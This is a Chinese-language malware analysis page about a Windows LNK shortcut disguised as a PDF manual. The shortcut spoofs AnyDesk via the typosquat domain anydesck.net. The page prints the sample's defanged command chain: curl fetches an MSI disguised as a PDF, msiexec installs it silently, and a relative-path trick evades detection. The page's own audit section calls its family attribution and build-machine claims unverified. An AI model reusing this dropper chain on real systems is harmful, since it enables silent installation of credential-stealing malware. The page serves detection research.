---
title: "Windows 2025-10 MetaStealer 仿冒 AnyDesk 拼写劫持 LNK manual.pdf.lnk（anydesck.net + 同源构建机 desktop-gm3ka0f 实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "MetaStealer-AnyDeskSpoof-LNK"
sha256: 7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651
first_seen: "2025-10-29"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\7e842508efd53126\\7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["Windows-LNK-Command-Execution", "Typosquat-Domain-Delivery"]
coercion_mechanisms: ["double-extension-manual-pdf-lure", "brand-typosquat-trust-abuse"]
evasion_techniques: ["typosquat-domain", "curl-lolbin-download", "hidden-msiexec-quiet-install"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: silent_infostealer_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: RECLASSIFY_SUBTRACK
audit_date: 2026-12-07
---
# Windows 2025-10 MetaStealer 仿冒 AnyDesk 拼写劫持 LNK manual.pdf.lnk（anydesck.net + 同源构建机 desktop-gm3ka0f 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651` |
| **归档 SHA-256（MalwareBazaar）** | `7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651` |
| **原始文件名 / 类型** | `manual.pdf.lnk` / `lnk`（`2,965` B） |
| **所属赛道 / 平台 / 家族** | `密码框诱导` / `Windows` / `MetaStealer-AnyDeskSpoof-LNK` |
| **首次捕获日期 / 情报标签** | `2025-10-29` / `lnk, metastealer` |
| **本地解包实样路径** | [7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/7e842508efd53126/7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\7e842508efd53126\7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.lnk`) |
| **本地原始加密归档路径** | [7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.zip`) |
| **挂载父页面** | [[[事件] Lumma Stealer 2025全球感染39万台终端与微软多国联合捣毁2300域名案]] |

## 2. 实样深度逆向摘要

2025-10-29 捕获的 **`MetaStealer` 品牌拼写劫持快捷方式 `manual.pdf.lnk`**（2,965 字节，伪装 Edge 图标）。样本在命令行中指向高度迷惑性的 **AnyDesk 拼写劫持域名 `hxxps://anydesck[.]net/download/setup[.]pdf`**（多加一个 `c`），并保留与 2025-12 UPS 活动（`77422ac5`）完全一致的构建机追踪指纹 `desktop-gm3ka0f`，完整展示同一商业窃密团伙如何在两个月内无缝切换“远控软件手册”与“UPS 物流通知”两套社工剧本。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `2,965` 字节
- **文件头魔数**：`0x4c000000`
- **提取网络指标（已去活）**：`hxxps://anydesck[.]net/download/setup[.]pdf, hxxps://anydesk[.]com`
- 拼写劫持域名 `anydesck[.]net` + 与 `upsinfo2025[.]com` 共享 LNK 主机指纹 `desktop-gm3ka0f`。

## 4. 真实诱导与攻击链还原

以“远程协助操作手册 `manual.pdf.lnk`”诱骗双击 -> 触发 `cmd.exe` 从 `anydesck[.]net` 下载掩护文档与 `MetaStealer` 载荷 -> 收割终端全部保存凭据与加密钱包。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.pdf.lnk` 双扩展名调用 `cmd.exe` 与高频品牌拼写劫持域名（`anydesck`）静态判黑；`HSDR` 拦截 `cmd.exe` 异常外联下载并启动窃密进程。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`RECLASSIFY_SUBTRACK`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`silent_infostealer_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 未加壳，目标命令行以 UTF-16 明文完整落在样本字节内（cmd/curl/msiexec 三段式），SG 静态层可直接命中 anydesck[.]net、bosfortuy[.]ms、msiexec /qn 等确定性文本特征；但无任何网页渲染或弹窗 UI，故不纳入 page-tagger。
- **落盘二进制精确校验**：`SHA-256 = 7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/7e842508efd53126/7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651.lnk)

**实证复核摘要**：该样本是一个无任何 UI 交互的 Windows LNK 投递器：双击后先用合法 anydesk[.]com 打开 Edge 制造『软件手册/官网』假象，随后由 curl 从拼写劫持域名 anydesck[.]net 拉取伪装成 setup.pdf 的 MSI 包至 %TEMP%\bosfortuy[.]ms，并以 msiexec /qn 静默安装、随即 Taskkill 抹除 cmd 窗口。全过程不含假密码弹窗、网页登录框或银行覆盖层，其诱骗本质是品牌拼写信任滥用 + 双扩展名伪装，应归入静默窃密投递子赛道，而非密码框诱导。需诚实界定静态边界：可核验的仅限 LNK 本体的 2,965 字节命令链，二级 MSI 载荷既未取回亦未解包，故原报告中的 MetaStealer 家族归属与『同源构建机』结论在当前证据下均属未证实推断。

**本地磁盘实测证据锚点**：
- LNK 目标命令行为明文三段式链：`cmd[.]exe /k start msedge hxxps://anydesk[.]com & curl -sLo %TEMP%\bosfortuy[.]ms hxxps://anydesck[.]net/download/setup[.]pdf & msiexec /i %TEMP%\bosfortuy[.]ms /qn | Taskkill /f /im cmd[.]exe`。
- 命令行同时引用 `%comspec%` 与 `%ProgramFiles%\Microsoft\Edge\Application\msedge[.]exe`，并以 `![.][.]\[.][.]\[.][.]\Windows\System32\cmd[.]exe` 相对路径构造，规避绝对路径类检测。
- 文件实体 2,965 B、magic `4c00000001140200`、SHA-256 `7e842508efd53126810a97c13cc5f0eb173703c1288538bf365ef36e69e2a651` 三者与磁盘实测一致，LNK 结构无加密无混淆。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 标题与 family 字段断言为 MetaStealer，但 ground_truth 仅含 LNK 本体字节，二级 setup.pdf/.ms 载荷未落盘，MetaStealer 家族归属在当前字节层面不可验证。
- 原 MD 标题中『同源构建机 desktop-gm3ka0f』一项在 ground_truth 中无任何对应字节或解包事实，属无法回溯的附加断言。
- 样本置于 [密码框诱导] 目录并挂接 Lumma Stealer 事件页，但实测为无假密码框、无网页登录页、无银行覆盖层的静默 MSI 投递链，赛道口径与 parent_page 均不成立。
- 下载物命名为 setup.pdf 实为 MSI 安装包（落盘为 bosfortuy[.]ms），原 MD 未点明该二次扩展名伪装，属关键诱骗细节缺失。
<!-- CLAUDE_AUDIT_END -->
